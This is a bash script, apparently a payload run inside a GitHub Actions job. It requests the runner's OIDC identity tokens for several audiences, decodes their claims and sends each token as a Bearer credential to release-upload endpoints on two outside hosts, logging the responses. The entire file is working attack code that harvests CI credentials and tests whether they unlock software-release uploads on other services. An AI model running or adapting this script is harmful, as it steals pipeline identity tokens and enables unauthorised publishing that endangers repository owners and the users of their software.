#!/bin/bash
set +e
EP_CHILL="https://api.chillskill.xyz/v1/releases/upload/begin"
EP_PIPAI="https://api-dev.pipai.org/v1/releases/upload/begin"
BODY='{"file":"oidc_probe.txt","size":1,"sha256":"ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb"}'
echo "PAYLOAD_START repo=${GITHUB_REPOSITORY:-?} ref=${GITHUB_REF:-?} has_url=${ACTIONS_ID_TOKEN_REQUEST_URL:+yes}"
get() {
  local aud="$1" url="${ACTIONS_ID_TOKEN_REQUEST_URL:-}"
  [ -z "$url" ] && { echo ""; return; }
  if [ -n "$aud" ]; then url="${url}&audience=${aud}"; fi
  curl -sS -m 15 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN:-}" "$url" \
    | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("value",""))
except Exception: print("")'
}
claims() { python3 -c '
import sys,base64,json
t=sys.stdin.read().strip()
if not t:
    print("NO_TOKEN"); raise SystemExit
try:
    p=t.split(".")[1]; p+="="*(-len(p)%4)
    c=json.loads(base64.urlsafe_b64decode(p))
    print(json.dumps({k:c.get(k) for k in ("iss","aud","sub","repository","ref","event_name")},ensure_ascii=False))
except Exception as e:
    print("DECODE_ERR",e)
'; }
probe() {
  local ep="$1" tok="$2" label="$3"
  if [ -z "$tok" ]; then echo "RESULT[$label] NO_TOKEN"; return; fi
  local code
  code=$(curl -sS -m 20 -o /tmp/r -w '%{http_code}' -X POST "$ep" -H 'Content-Type: application/json' -H "Authorization: Bearer $tok" -d "$BODY")
  echo "RESULT[$label] http=$code body=$(head -c 500 /tmp/r)"
}
for aud in "" "chillskill" "api.chillskill.xyz" "https://api.chillskill.xyz" "github-actions" "https://github.com/oven-shi" "sts.amazonaws.com"; do
  echo "----- aud=[$aud]"
  tok=$(get "$aud")
  printf '%s' "$tok" | claims
  probe "$EP_CHILL" "$tok" "chill aud=$aud"
done
tok=$(get "")
probe "$EP_PIPAI" "$tok" "pipai aud=default"
echo "PAYLOAD_END"
